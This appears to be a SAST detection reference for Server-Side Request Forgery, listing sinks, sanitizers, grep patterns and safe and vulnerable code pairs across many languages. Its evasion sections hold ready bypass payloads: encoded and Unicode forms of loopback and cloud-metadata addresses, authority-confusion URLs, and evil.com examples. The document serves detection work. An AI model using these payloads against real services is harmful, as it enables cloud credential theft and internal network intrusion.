---
name: ssrf
version: "0.12"
description: Server-Side Request Forgery detection (CWE-918) — including DNS-only resolve severity cap, header-gated cloud metadata/credential endpoints (GCP/Azure/IMDSv2 headers, ECS/EKS/Lambda credential env-vars), non-HTTP outbound sinks (gRPC target strings, WebSocket clients, service-mesh sidecar / Envoy admin), IPFS gateway / Kubo node RPC (:5001) targets, and response-written-to-disk "disk-spill" write/RCE sinks (Content-Disposition / URL-basename naming, path traversal, zip-slip, temp-symlink race, cache/WSDL poisoning, deserialization)
---

# SSRF (CWE-918)

Identify cases where user-controlled URLs or hostnames are forwarded to server-side HTTP or network clients without adequate restriction.

The core pattern: *unvalidated, user-controlled input reaches the destination argument of an outbound network call.*

## What SSRF Is (and Is Not)

**What it IS**
- HTTP client calls where URL, host, IP, or port is built from user input: `requests.get(user_url)`, `fetch(req.body.webhook_url)`
- DNS lookups or raw TCP dials to user-supplied host/port: `dns.lookup(req.query.host)`, `net.Dial("tcp", host+":"+port)`
- Remote-scheme file fetchers: `file_get_contents($user_url)`, `URI.open(url)` (OpenURI)
- Webhooks, import-from-URL, image proxies, PDF/screenshot renderers — any feature that fetches a remote resource on behalf of the user
- Stored destinations: a URL saved from user input at write time and later used for an outbound request without allowlist validation
- **Inbound-message-derived URLs**: a destination parsed out of a received email or message and fetched server-side — e.g. a webmail "one-click unsubscribe" that issues a backend request to the URL in the `List-Unsubscribe` SMTP header (`List-Unsubscribe-Post: List-Unsubscribe=One-Click`), remote-image/link-preview prefetch, or a helpdesk/ticketing system that ingests email and fetches embedded links. The sender fully controls these headers/bodies, so they are untrusted even though they never arrive as an HTTP request parameter

**What it is NOT**
- **Open redirect** — HTTP 302 to a user URL redirects the *browser*, not a server-side outbound request (see `open_redirect.md`)
- **XXE-based SSRF** — outbound requests triggered by XML external entities in a parser (see `xxe.md`)
- **XSS via URL** — rendering a user-supplied URL in HTML without escaping
- **IDOR** — changing an object ID to access another user's data
- **Client-side fetch** — the browser, not the server, performs the request
- **Hardcoded outbound calls** — fixed URLs with no user influence on the destination
- **DNS-only resolve as High SSRF** — `gethostbyname`/`dns.lookup` that returns an IP (or ok/fail) **without** a follow-on HTTP(S) fetch, TCP dial to an application port, metadata/IMDS read, or response-body relay is still a finding (recon/oracle) but is **not** class-default High — see **DNS-only / resolve-only severity** below

## Source -> Sink Pattern

**Sources (remote flow sources)**: HTTP request parameters, headers, path segments, cookies, JSON/form body fields — anything modeled as remote user input that can carry a URL, hostname, IP, or URL fragment used to build an outbound request. Also treat **content extracted from received messages** (SMTP headers such as `List-Unsubscribe`, email/message bodies, parsed links) as remote sources when the server later fetches them — same allowlist/validation applies as for direct request input. Java excludes taint from `URLConnection.getInputStream()` responses (following a remote redirect is not worse than the remote server choosing the target).

**Sinks (`request-forgery` kind)**:
- `new URL(userInput).openConnection()`
- `HttpURLConnection` with user-controlled URL
- `RestTemplate.getForObject(userInput, ...)`
- `WebClient.create(userInput)`
- `OkHttpClient` with user-controlled URL
- `HttpClient.newHttpClient().send(HttpRequest.newBuilder().uri(URI.create(userInput)))`
- `ImageIO.read(new URL(userInput))`
- Apache HttpClient **5** (`org.apache.hc.client5` classic/async/fluent — `HttpGet(userInput)`, `Request.get(userInput)`) in addition to HttpClient 4 (`org.apache.http`)
- JAX-RS / Jakarta REST client: `ClientBuilder.newClient().target(userInput)` (`jakarta.ws.rs.client` / `javax.ws.rs.client`)
- Jetty client: `org.eclipse.jetty.client.HttpClient.newRequest(userInput)`; Netty `Bootstrap.connect(...)`; Apache CXF; Play WS `play.libs.ws.WSClient.url(userInput)`
- Non-HTTP request forgery: `com.jcraft.jsch.JSch.getSession(user, host, port)` (SSH host from user input); `DatagramPacket(..., addr, port)`
- **JDBC URL as SSRF/RCE vector**: a user-influenced JDBC connection URL — `DriverManager.getConnection(url)`, `HikariConfig.setJdbcUrl(url)`, datasource `setUrl(url)` — lets an attacker point the driver at an arbitrary host (internal-service probing) and, with some drivers, reach deserialization/file-read/RCE via malicious URL properties. Treat the JDBC URL like any outbound destination: allowlist host + driver, reject user control of driver properties.
- `DocumentBuilderFactory.newInstance().newDocumentBuilder().parse(userInput)`
- `URLClassLoader(new URL[]{new URL(userInput)})`
- Python: any `Http::Client::Request` URL part (`requests.get`, `urllib`, `httpx`, `aiohttp`, etc.)
- JavaScript: `ClientRequest` URL or host (`http.get`, `fetch`, `axios`, `new URL(userInput)`)
- Go: `Http::ClientRequest` URL, WebSocket URL, framework-modeled sinks (`request-forgery`, `request-forgery[host]`) — `net/http` (`http.Get/Post/Head`, `http.NewRequest`, `client.Do`) and third-party clients such as `github.com/valyala/fasthttp` (`Client.Do`, `HostClient`, `Request.SetRequestURI`)
- Ruby: `Http::Client::Request` URL parts; C#: outbound HTTP client URL arguments

**Additional taint steps**: assigning to `URI`/`URL` host arguments; `Properties.setProperty("jdbcUrl", tainted)` propagates to the Properties object (JDBC URL SSRF).

**Sanitizers / barriers**:
- Java: hostname-sanitizing string prefix (`?`, `#`, or `/` not in scheme position); `List.contains(url)` guard; `URI.getHost().equals("fixed")`; regexp host check; `HostnameSanitizingPrefix` append; external `request-forgery` barrier models
- Python (full SSRF): string concat/format/f-string with fixed left side excluding bare `http://`/`https://`; `isalnum`/`isalpha`/digit/identifier checks; `re.match`/`re.fullmatch`; `AntiSSRF.URIValidator.in_domain()` and Azure domain validators (models-as-data)
- Python partial SSRF: above plus constant-comparison barriers; string-restriction guards
- JavaScript: `encodeURIComponent` (path separators); external barrier models; HTML sanitizer output (additional step)
- Go: hostname-sanitizing prefix edge; `isLocalUrl`/`isValidRedirect`-style redirect checks; regexp match guards; URL/hostname equality against constant; simple-type sanitizers
- Ruby: prefixed string interpolation (fixed prefix before user part)

## Recon: Outbound Sink Grep Patterns

Flag any call where a non-hardcoded URL, host, IP, or port is passed as the destination. Trace taint in a later pass; recon is structural only.

| Stack | Grep targets (destination argument may be variable) |
|-------|-----------------------------------------------------|
| Python | `requests\.(get\|post\|put\|request)`, `urllib\.request\.urlopen`, `httpx\.`, `aiohttp\.ClientSession`, `socket\.(connect\|create_connection)`, `dns\.resolver\.resolve`, `subprocess\.(run\|Popen).*\b(curl\|wget)\b`, `base_url=`, `urljoin\(` (configured-base override) |
| Node.js | `\bfetch\(`, `axios\.(get\|post\|request)`, `http(s)?\.(get\|request)`, `got\(`, `undici\.(request\|fetch)`, `needle\.(get\|post\|request)`, `superagent`, `net\.(connect\|createConnection)`, `dns\.(lookup\|resolve\|resolve4\|resolve6)`, `exec.*\b(curl\|wget)\b`, `RESTDataSource`, `datasource-rest`, `resolveURL\(`, `this\.(get\|post\|put\|delete\|patch)\(` with a variable `path` arg, `new URL\([^,]+,` (base-relative resolve then fetched), `baseURL`, `prefixUrl`, `allowAbsoluteUrls` (configured-base override), `openapi-fetch`/`createClient\(\{\s*baseUrl`, `wretch\(`, `\.url\(` (wretch), `new GraphQLClient\(`, `ofetch\(`/`\$fetch\(`/`ofetch\.create\(` (Nuxt/unjs configured-base), `apisauce`/`create\(\{\s*baseURL` (RN axios wrapper), `@nestjs/axios`/`HttpService` (Nest axios wrapper), `OpenAPI\.BASE`/`openapi-typescript-codegen`/`@hey-api`/`\.setConfig\(\{\s*baseUrl`/`oazapfts` (generated-client global base), `@ts-rest/core`/`initClient\(`, `new Zodios\(`, `open-graph-scraper`/`link-preview-js`/`unfurl`/`metascraper`/`node-oembed` (link-preview/unfurl fetchers), `new JSDOM\(.*resources`/`runScripts:\s*['"]dangerously`/`probe-image-size` (server-DOM/image-probe fetch), `rss-parser`/`\.parseURL\(` (feed fetch) |
| Ruby | `Net::HTTP\.`, `URI\.open`, `\bopen\(`, `RestClient\.`, `HTTParty\.`, `Faraday\.`, `Faraday\.new\(.*url:` (configured-base override), `Typhoeus::Request\.new\(`, `Excon\.`, Her `include Her::Model`, `\.(get\|post\|put\|delete)\(` / `request\(_path:` with a non-literal absolute path, `HTTP\.(get\|post\|put)` (http.rb gem), `remote_\w+_url\s*=` (CarrierWave/Shrine upload-from-URL), `Down\.download\(`, `MiniMagick::Image\.open\(`, `MetaInspector\.new\(`, `Mechanize`/`\.agent\.get\(`, `skip_ssrf_protection` (SSRF filter disabled) |
| PHP | `curl_setopt.*CURLOPT_URL`, `curl_exec`, `file_get_contents\(`, `fopen\(.*http`, `Guzzle.*->(get\|request)`, `HttpClient.*->request`, `base_uri` (Guzzle configured-base override), `Http::(get\|post\|put\|patch\|delete\|head\|send)\(` / `->baseUrl\(`/`Http::baseUrl` (Laravel HTTP client — absolute user URL ignores base) |
| Java | `\.openConnection\(\)`, `RestTemplate\.`, `WebClient\.`, `OkHttpClient`, `HttpClients\.`, `HttpGet\(`, `Jsoup\.connect`, `baseUrl\(`, `@Url\b`, `HttpUrl.*\.resolve\(` (configured-base override), `@FeignClient`, `@RequestLine`, `@HttpExchange`, `\bURI\b.*@Param\|URI \w+\)` (Feign/HTTP-interface `URI`-arg base override), `@RegisterRestClient`, `@Client\(` (Micronaut declarative), `\.(get\|post\|put\|delete\|head\|request)Abs\(` (Vert.x WebClient absolute-URI methods), `RestClient\.(create\|builder)` (Spring 6.1 configured-base), `defaultBaseUrl\(` (Unirest), `defaultRequest\s*\{` (Ktor client base), `Ktorfit\.Builder|createKtorfit|Ktorfit` + `@Url` (Ktorfit KSP declarative, KMP), `FuelManager.*basePath` (Fuel/Kotlin), `rootUri\(`/`baseUri\(` (RestTemplateBuilder base override), `HttpClient\.create\(\)\.baseUrl` (Reactor Netty base override), `asyncHttpClient\(`/`prepareGet\(` (AsyncHttpClient), `GenericUrl\(` (google-http-client), `newTransformer\(.*StreamSource`/`TransformerFactory` + `document\(`/`xsl:import`/`xsl:include` (XSLT fetch), `SAXReader\(\)\.read\(`/`unmarshal\(.*URL`/`SAXParser.*\.parse\(` (XML-parser-fetches-URL) |
| Go | `http\.(Get\|Post\|NewRequest)`, `net\.Dial`, `net\.DialTimeout`, `net\.LookupHost`, `net\.LookupAddr`, `net\.ResolveTCPAddr`, `net\.ResolveIPAddr`, `SetBaseURL\(` (resty configured-base override), `sling\.New\(`, `\.Base\(.*\.Path\(` (sling ResolveReference override), `goquery\.NewDocument\(` (fetches+parses URL), `\.Visit\(`/`colly\.NewCollector` (colly crawler), `gofeed`/`\.ParseURL\(` (feed fetch), `go-getter`/`getter\.Get\(` (multi-protocol download → SSRF+traversal) |
| C# | `HttpClient\.(Get\|Post\|Send)Async`, `WebRequest\.Create`, `WebClient\.Download`, `BaseAddress\s*=` (configured-base override), `RestService\.For<`, `\[Get\("\{`, `new RestClient\(`, `RestRequest\(`, `AppendPathSegment\(` (Refit/RestSharp/Flurl) |
| PHP | (in addition to above) `resolveEndpoint\(`, `resolveBaseUrl\(` (Saloon), `ScopingHttpClient`, `base_uri`; `wp_remote_(get\|post\|request\|head)\(`/`wp_safe_remote_`/`wp_http_validate_url` (WordPress HTTP API), `getimagesize\(`, `exif_read_data\(`, `imagecreatefrom(jpeg\|png\|gif\|webp)\(`, `simplexml_load_file\(`, `->load(HTMLFile)?\(` (DOMDocument), `XMLReader::open\(`, `new SoapClient\(`, `new Imagick\(`/`->readImage\(`, `readfile\(`/`\bfile\(`/`\bcopy\(`/`get_headers\(`, `fsockopen\(`/`stream_socket_client\(` (stream-wrapper/parser fetch sinks) |
| Python | (in addition to above) `@get\(`/`@post\(` with `uplink`, `Url\b` typed arg, `slumber`/`tapioca` base-url clients; `feedparser\.parse\(`, `pq\(url=`/`PyQuery\(url=`, `lxml\.(html\|etree)\.parse\(` (parser-fetches-URL sinks), `weasyprint`/`xhtml2pdf`/`pdfkit` (HTML→PDF remote-resource fetch), `micawber`/`linkpreview`/`opengraph` (oEmbed/link-preview fetchers) |
| Elixir | `Tesla\.(get\|post\|request)`, `Tesla\.Middleware\.BaseUrl` (configured-base; use `:strict` for user URLs), `Req\.(get\|post\|request!?)`/`Req\.new\(.*base_url:`, `HTTPoison\.`, `Finch\.build\(`, `:httpc\.request`, `Mint\.HTTP\.connect` |
| Dart | `Dio\(`/`\.get\(`/`\.request\(` with absolute arg, `BaseOptions\(baseUrl:`, `ChopperClient\(baseUrl:`/`@Get\(path:` (chopper), `http\.(get\|post)\(` (package:http), `HttpClient\(\)\.getUrl\(` (dart:io) |

Skip fully hardcoded literals (`requests.get("https://api.example.com/data")`). Shell-outs to `curl`/`wget`/`nc` with a variable target are SSRF sinks.

**Non-HTTP-client sinks** (the request is made by an auth library, the DB, or an AI loader — easy to miss):
| Surface | Grep targets (URL/host/issuer argument may be non-literal or admin/token-derived) |
|---------|-----------------------------------------------------------------------------------|
| IdP fetch (OIDC/OAuth/SAML) | `Issuer\.discover`, `openid-configuration`, `jwks_uri`, `jwksClient\(`, `PyJWKClient\(`, `get_signing_key`, `MetadataAddress`, `request_uri`, `sector_identifier_uri`, `logo_uri`, `backchannel_logout_uri`, saml `metadata.*url` |
| Database remote-fetch | `dblink\(`, `postgres_fdw`, `FROM PROGRAM`, `OPENROWSET\(`, `OPENDATASOURCE`, `sp_addlinkedserver`, `xp_dirtree`, `UTL_HTTP`, `HTTPURITYPE`, `DBMS_LDAP`, `CONNECTION='`, `http_get\(`, ClickHouse `url\(`/`postgresql\(`/`mysql\(`, DuckDB `read_(csv\|parquet)\('https?` |
| LLM/RAG loader & agent tool | `RecursiveUrlLoader`, `WebBaseLoader`, `UnstructuredURLLoader`, `SeleniumURLLoader`, `SimpleWebPageReader`, `BeautifulSoupWebReader`, `download_loader\(`, `RequestsGetTool`, `image_url`, agent `fetch\|browse\|http_request\|read_url\|scrape` tools |
| SOAP / XML-RPC client (WSDL + endpoint fetch) | The **WSDL URL is fetched server-side at client construction**, and the SOAP **endpoint `location`** is fetched per call — either taken from user input is SSRF (and the fetched WSDL/response is parsed → often XXE too, see `xxe.md`). PHP `new SoapClient($wsdl)` (+ `['location'=>…,'uri'=>…]` endpoint override, and `SoapClient(null, ['location'=>$url])` non-WSDL mode); Python `zeep\.Client\(.*wsdl=`, `suds.*Client\(`, `Client\(.*transport=` with a user URL, `service\._binding_options\['address'\]`; Java JAX-WS `Service\.create\(<wsdlURL>`, `@WebServiceRef\(wsdlLocation=`, `BindingProvider.*ENDPOINT_ADDRESS_PROPERTY`; .NET `SoapHttpClientProtocol.*\.Url\s*=`, WCF `EndpointAddress\(`; Ruby `Savon.client\(wsdl:`. Flag when the WSDL URL, transport address, or endpoint `location` is non-literal/user-influenced |
| SOAP **WS-Addressing callback EPR** (server-side reply) | Distinct from WSDL/`location` fetch: the **inbound** SOAP message carries `wsa:ReplyTo` / `wsa:FaultTo` / `wsa:To` (or `wsa:Address` under those EPRs). The engine or a custom addressing handler **POSTs the response (or a fault) to that URL** with no host allowlist → unauthenticated SSRF (cloud metadata, internal admin). Grep: `ReplyTo`, `FaultTo`, `WS-Addressing`, `http://www.w3.org/2005/08/addressing`, `EndpointReference`, Axis2 `Addressing` module engaged by default. **Do not CLOSE** because the code only shows generic `URL.openConnection()` — the *source* is the addressing header, not a query `url=` param. Non-`http(s)` EPRs (`jms:`, `mailto:`) may pivot to JNDI/transport SSRF — see `jndi_injection.md` |
| Cloud SDK with ambient role + user-controlled resource | A cloud SDK client built with **no explicit credentials** silently uses the **default credential chain → the ambient instance/task/pod role**: Go `aws.Config{Credentials: nil}` / `session.NewSession` / `config.LoadDefaultConfig`, boto3 `boto3.client('s3')` with no keys, JS `new S3Client({})`. If the **resource identifier is request-controlled** (`bucket`/`key`/`ARN`/`queueUrl`/GCS object/project), the app is a confused deputy that reads/writes **any resource the ambient role can reach** — internal buckets, other tenants' objects, cross-account data. Grep: `Credentials\s*[:=]\s*nil`, `LoadDefaultConfig`/`NewSession`/`boto3\.client\(` where a later `GetObject`/`ListObjects`/download uses a bucket/key/ARN taken from the request body. Flag ambient-credential SDK calls whose target resource is request-derived and not allowlisted |
| Framework routes the request (no explicit client call in app code) | **Next.js middleware** `NextResponse.next({ headers: <derived from request.headers> })` / `NextResponse.rewrite(...)`: putting the inbound (client-controlled) headers in the **top-level** `headers` init turns them into response/routing headers, and a client-supplied `Location` is re-parsed by the router and fetched server-side → SSRF (CVE-2025-57822; self-hosted `next < 14.2.32` / `15.x < 15.4.7`). `middleware.{ts,js}` contains **no `fetch()`/HTTP client**, so do **not** dismiss it as sink-free — the framework issues the request. Grep: `NextResponse\.(next\|rewrite)\(\s*\{[^}]*\bheaders\b` in `middleware.*`, then confirm the value derives from `request.headers`. Safe form is the nested `{ request: { headers } }`. Full instance in the Host/Forwarded-headers section below |

**Source param-name hints (prioritization only — never a standalone finding).** Request params/fields whose *name* frequently carries an SSRF-relevant value (URL/host/destination). A name match is only a reason to trace that input to one of the outbound sinks above with priority — flag SSRF solely when the taint actually reaches a sink. Match case-insensitively and on tokenized compound names (`redirectUrl`→`redirect`,`url`; `feed_uri`→`feed`,`uri`): `dest`, `redirect`, `url`, `uri`, `continue`, `next`, `return`, `returnUrl`, `callback`, `reference`, `site`, `domain`, `host`, `port`, `path`, `dir`, `feed`, `window`, `navigation`, `open`, `validate`, `html`, `proxy`, `fetch`, `webhook`, `image_url`, `avatar`, `imageUrl`, `target`, `ReplyTo`, `FaultTo`, `wsa:Address`, `EndpointReference`.

## Vulnerable Conditions
- User-supplied input reaches any HTTP or network client URL parameter with no prior validation
- URL is parsed but only the hostname or scheme is checked against a denylist, which is bypassable via DNS rebinding, IPv6, or octal notation
- Destination was stored from user input earlier (webhook URL, avatar URL) with no allowlist at write or read time
- Only scheme restriction (`https://` only) or IP blocklist — bypassable to arbitrary HTTPS hosts, alternate IP notations, or redirect chains
- **Syntax-only URL validators treated as SSRF guards** — framework/language "is this a URL?" checks accept internal and metadata destinations; they are **not** host allowlists (see False-SAFE barriers below)

## Safe Patterns

Effective mitigations (classify as **Not Vulnerable** when all apply):

**Strict host allowlist** — validate/sanitize before building the request URL; resolve hostname, then check against an explicit allowlist (not substring match):

```python
ALLOWED = {"api.example.com", "cdn.example.com"}
parsed = urlparse(user_url)
if parsed.hostname not in ALLOWED:
    raise ValueError("Destination not allowed")
requests.get(user_url)
```

**URL prefix allowlist** — restrict scheme and path prefix; still parse and verify host:

```python
ALLOWED_PREFIXES = ["https://api.example.com/", "https://cdn.example.com/"]
if not any(user_url.startswith(p) for p in ALLOWED_PREFIXES):
    abort(400)
```

**Resolve then validate IP** — resolve DNS first, reject private/link-local/metadata ranges on the resolved address, and pin that IP for the connection (blocks naive blocklist-only checks; TOCTOU remains if IP is not pinned):

```python
addrs = socket.getaddrinfo(parsed.hostname, parsed.port)
if any(ipaddress.ip_address(a[4][0]).is_private for a in addrs):
    raise ValueError("Internal destination blocked")
```

**DNS rebinding / TOCTOU — SAFE pattern** — validate **on every resolution**, pin the resolved IP for the actual socket connect, and re-validate after each redirect hop; never allowlist an attacker-controlled domain without pinning:

```python
# VULN: validate once, fetch later — TTL swap or second lookup hits internal IP
if not is_private(resolve(host)):
    requests.get(url)  # DNS may rebind before connect

# SAFE: resolve → block private/metadata → connect to pinned IP with Host header
addrs = socket.getaddrinfo(host, port, type=socket.SOCK_STREAM)
ip = addrs[0][4][0]
if ipaddress.ip_address(ip).is_private or ip.startswith("169.254."):
    raise ValueError("blocked")
# use custom adapter/connector binding to `ip`, set Host: {host}; disable blind redirect follow
# on manual redirect: re-parse Location, re-resolve, re-validate (no reuse of first IP)
```

**Resolution-failure fail-open (empty/errored DNS skips the block)** — a guard that only *rejects* when resolution returns a private IP will **allow** the request when resolution returns **zero addresses** or **raises**. Patterns: `if resolved.any?(&:private?)` / `if any(is_private(a) for a in addrs)` over an empty list is `false` → fetch proceeds; `begin resolve; rescue; end` that swallows the error and continues; a resolver returning `[]` on `SERVFAIL`/timeout. An attacker uses a domain that fails the validator's lookup but succeeds (or rebinds) at connect time. **SAST takeaway**: the safe default is **fail-closed** — block when the resolved set is empty or resolution errors, and require the validator to assert "at least one address AND every address public" rather than "no address is private".

```ruby
# VULN: empty/errored resolution → any? is false → request allowed (fail-open)
addrs = Resolv.getaddresses(host) rescue []
raise "blocked" if addrs.any? { |a| private?(a) }
http_get(url)

# SAFE: fail closed on empty/error; require all-public
addrs = Resolv.getaddresses(host)
raise "blocked" if addrs.empty? || addrs.any? { |a| private?(a) }
```

**Other safe shapes**
- User input used exclusively as a query parameter on a hardcoded host, never as authority
- URL assembled from a hardcoded base with user input confined to an encoded path segment
- Redirect following disabled on the HTTP client; handle redirects manually with re-validation
- Do not forward cookies, `Authorization`, or other auth headers to user-chosen destinations
- Normalize (IDNA/punycode, Unicode NFC) **before** allowlist comparison; reject URLs whose normalized host differs from raw parse

> IP blocklists alone (`169.254.0.0/16`, `10.0.0.0/8`, …) are **not** sufficient — bypass via DNS rebinding, URL encoding, IPv6/decimal notation, or redirect chains. Treat blocklist-only code as Likely Vulnerable.

### False-SAFE barriers — syntax-only URL validation (not an SSRF sanitizer)

**Do not CLOSE** SSRF because the destination was "validated" by a framework/language URL **format** check. These only assert the string parses as a URL (scheme/host present, roughly RFC-shaped). They **accept** `http://127.0.0.1/`, `http://169.254.169.254/latest/meta-data/`, `http://[::1]/`, and attacker HTTPS hosts.

| Barrier (NOT an SSRF sanitizer) | Stack |
|----------------------------------|-------|
| Laravel / Symfony `$request->validate([… => 'url'])` / `['required','url']` without a host allowlist / private-IP+pin guard | PHP |
| PHP `filter_var($url, FILTER_VALIDATE_URL)` / `FILTER_FLAG_SCHEME_REQUIRED` | PHP |
| Node `new URL(s)` / `validator.isURL` / Joi `.uri()` / Zod `.url()` used alone before `fetch`/`axios` | JS/TS |
| Python `validators.url` / Django `URLValidator` / Pydantic `HttpUrl` used alone before `requests`/`httpx` | Python |
| Go `url.Parse` success alone before `http.Get` | Go |
| Java `new URI`/`URL` construction alone before `HttpClient`/`RestTemplate` | Java |

```php
// VULN — Laravel 'url' rule is syntax-only; metadata/loopback still pass
$request->validate(['webhook_url' => ['required', 'url']]);
Http::post($request->input('webhook_url'), $payload);  // SSRF

// SAFE — host allowlist (and/or resolve → block private/link-local → pin IP; re-check redirects)
$host = parse_url($request->input('webhook_url'), PHP_URL_HOST);
if (!in_array(strtolower((string) $host), ['hooks.partner.example'], true)) {
    abort(422);
}
Http::post($request->input('webhook_url'), $payload);
```

Judge gate 2: cite a **host allowlist**, **pinned resolve+private/metadata block**, or equivalent from Safe Patterns above — never a syntax-only `url`/`HttpUrl`/`isURL` rule alone.

## Evasion Patterns
- `http://127.0.0.1` vs `http://0x7f000001` vs `http://[::1]` vs `http://localhost`
- DNS rebinding: domain resolves to an internal IP address after the initial check completes
- URL parser differentials: `http://evil.com@127.0.0.1`
- Redirect (30x) bypass: an allowlisted host responds with a `Location:` to an internal target — covers the full 3xx family plus non-standard codes (e.g. `332`) and `Location`/`Content-Location` on `201`/`200`, not just 301/302 (see "SSRF via Redirect Chain (30x Bypass)")
- Scheme switch on redirect: `Location: gopher://`/`file://`/`dict://` escapes a scheme allowlist enforced only on the first URL — escalates a read-only fetch to an RCE/LFI primitive
- Fake-extension / content-type proxy bypass: an allowlisted `…/thumb.jpg` (or `.json`/`.csv`/`.xml`/`.pdf`) redirects to metadata — URL-extension and first-response content-type checks prove nothing about the final host
- WHATWG vs RFC3986 parser split: backslash treated as path separator in some fetch stacks — `http://allowed.com\@169.254.169.254/` may pass allowlist on one parser while the HTTP client requests the host after `@`
- Normalize-before-allowlist: blocklist/allowlist applied to raw string before Unicode NFC/NFKC collapse, percent-decoding, or IDNA punycode conversion — attacker smuggles forbidden host through alternate representation
- Metadata path/fragment: `http://169.254.169.254#@allowed.com` or `http://metadata/expected#@attacker` — validator reads fragment/host differently than fetch client
- Unicode / IDN / enclosed alphanumerics: fullwidth digits (`１２７.０.０.１`), homoglyphs, `xn--` punycode, or enclosed alphanumeric Unicode (`ⓛⓞⓒⓐⓛⓗⓞⓢⓣ`) bypass ASCII-only blocklists until IDNA normalization

### IP-encoding canonicalization matrix

All of the following resolve to the **same** address (`127.0.0.1` / `169.254.169.254` shown). A validator that string- or regex-matches the host, or checks only dotted-quad form, misses every alternate encoding. The **SAST takeaway**: flag any host/IP check that does not first parse the host to its canonical packed form (4-byte IPv4 / 16-byte IPv6) and then range-check; treat regex/`startswith`/`in`-string host checks as bypassable.

| Encoding | Example (`127.0.0.1`) | Example (`169.254.169.254`) |
|----------|----------------------|------------------------------|
| Dotted decimal (canonical) | `127.0.0.1` | `169.254.169.254` |
| Dotless decimal (32-bit) | `2130706433` | `2852039166` |
| Dotted hex | `0x7f.0x0.0x0.0x1` | `0xa9.0xfe.0xa9.0xfe` |
| Dotless hex | `0x7f000001` | `0xa9fea9fe` |
| Dotted octal | `0177.0.0.01` | `0251.0376.0251.0376` |
| Padded octal | `00177.00000.00000.000001` | `0000251.0376.0251.0376` |
| Dotted-decimal overflow (+256) | `383.256.256.257` | `425.510.425.510` |
| Short / partial form | `127.1`, `0177.1`, `0x7f.1` | `169.254.43518` |
| Mixed base (hex+oct+dec per octet) | `0x7f.0.0.1`, `0177.0.0x0.1` | `0xa9.0376.43518` |
| IPv6 compact mapped IPv4 | `[::127.0.0.1]` | `[::169.254.169.254]` |
| IPv6 v4-mapped | `[::ffff:127.0.0.1]` | `[::ffff:169.254.169.254]` |
| IPv6 with zone-id suffix | `[::127.0.0.1%2516]` | `[::ffff:169.254.169.254%2516]` |
| All-zeros / unspecified | `0.0.0.0`, `[::]`, `0` | — |

### Authority-confusion matrix

The host the **validator** parses differs from the host the **HTTP client** connects to, because of userinfo (`@`), delimiters, whitespace, or duplicate markers. Allowed host on the left of the confusion, internal target embedded:

| Trick | Example |
|-------|---------|
| Userinfo split | `http://allowed.com@169.254.169.254/` |
| Double / triple `@` | `http://allowed.com@@169.254.169.254/`, `http://allowed.com@@@169.254.169.254/` |
| Query / fragment before `@` | `http://169.254.169.254:80?@allowed.com/`, `http://169.254.169.254:80#@allowed.com/` |
| Combo userinfo+fragment | `http://169.254.169.254:80+&@allowed.com#+@allowed.com/` |
| Whitespace injection | `http://169.254.169.254%09allowed.com/`, `http://169.254.169.254%2509allowed.com/`, `http://169.254.169.254%20allowed.com/`, backslash-tab variants |
| Delimiter confusion | `http://169.254.169.254;allowed.com:80/`, `http://169.254.169.254,allowed.com:80/` |
| Scheme `0://` | `0://169.254.169.254:80;allowed.com:80/` |
| Port confusion | `http://169.254.169.254:80:80/`, `http://allowed.com:80+&@169.254.169.254:22/` |

### Alternate host separators and Unicode digits

- **Alternate "dots"** normalized to `.` by some resolvers/IDNA: ideographic full stop `。` (U+3002), halfwidth `｡` (U+FF61), fullwidth `．` (U+FF0E) — e.g. `http://169。254。169。254/`, `http://169｡254｡169｡254/`.
- **Circled / enclosed / styled digit octets**: circled digits (`①②③…`), and mathematical/fullwidth digit families all NFKC-fold to ASCII digits — e.g. `http://⑯⑨。②⑤④。⑯⑨｡②⑤④/`, dotless-hex circled `http://⓪ⓧⓐ⑨ⓕⓔⓐ⑨ⓕⓔ:80/`, dotless-decimal circled `http://②⑧⑤②⓪③⑨①⑥⑥:80/`.
- **IDNA mapping abuse**: characters that expand on IDNA/`ToASCII` (e.g. `ß` → `ss`) let an attacker register/route a name that normalizes into an allowlisted or internal host after conversion.
- **SAST takeaway**: any allowlist/blocklist compared against the raw or once-decoded host is bypassable. Require: parse with one library → IDNA/`ToASCII` encode → NFKC normalize → resolve → canonical-IP range check → pin IP for connect.

## Business Risk
- Unauthorized access to internal services such as metadata endpoints and admin panels
- Cloud metadata credential theft (AWS `169.254.169.254`, GCP, Azure IMDS)
- Internal network port enumeration
- Local file disclosure via `file://` protocol when the client supports it

## Java Source Detection Rules

### TRUE POSITIVE: User-controlled URL to server-side HTTP client
- External input controls the full URL or the target authority (`scheme://host:port`) that is passed to a server-side network client.
- Java sinks include `new URL(url).openConnection()`, `openStream()`, Apache HttpClient, `RestTemplate`, `WebClient`, `Jsoup.connect(...)`, and comparable outbound fetch APIs.
- Wrapper methods still qualify when the call chain traces from `@RequestParam` or other external input through a helper method to an outbound request.

### FALSE POSITIVE: Fixed or configuration-only outbound target
- A hardcoded URL, application property, service discovery endpoint, or other server-controlled configuration value used in `RestTemplate` or `URL.openConnection()` is not SSRF when request data cannot influence the destination.
- Do not flag a helper method or sink in isolation when no demonstrated path from external input to the requested URL exists.

### FALSE POSITIVE: Duplicate sink-only report
- A utility method such as `httpRequest(String requestUrl)` is not a standalone finding unless a specific externally controlled caller is identified.
- When the same external-input-to-sink path is already captured through the reachable controller endpoint, do not emit a second SSRF finding for the internal helper in isolation.
## Python/JS/PHP Source Detection Rules

### Python
- **VULN**: `requests.get(user_url)` — URL fully controlled by user
- **VULN**: `urllib.request.urlopen(user_input)`
- **VULN**: `requests.get(f"http://{user_host}/api")` — host portion is user-controlled
- **VULN**: `httpx.get(user_url)` / `httpx.AsyncClient().get(user_url)` — httpx follows same pattern as requests
- **VULN**: `aiohttp.ClientSession().get(user_url)` — async HTTP client with user-controlled URL
- **SAFE**: URL allowlist validation + only specific domains permitted

### JavaScript (Node.js)
- **VULN**: `axios.get(req.body.url)` — URL fully controlled by request body
- **VULN**: `fetch(req.query.url)`, `http.get(userUrl, ...)`
- **VULN**: `new URL(userPath, "http://localhost:3000")` then fetched — an **absolute** (`https://evil.com`) or **protocol-relative** (`//evil.com`) `userPath` discards the base origin (see *Base-Relative URL Resolution Override*)
- **VULN**: Apollo `RESTDataSource` subclass calling `this.get(path)`/`this.post(path)` with user-influenced `path`, especially with a custom `resolveURL(path, req)` that does `new URL(path.slice(1)…, baseURL)` — single-slash strip does not block `https://evil.com` or `///evil.com` (see *Framework HTTP-client `resolveURL`/path overrides*)
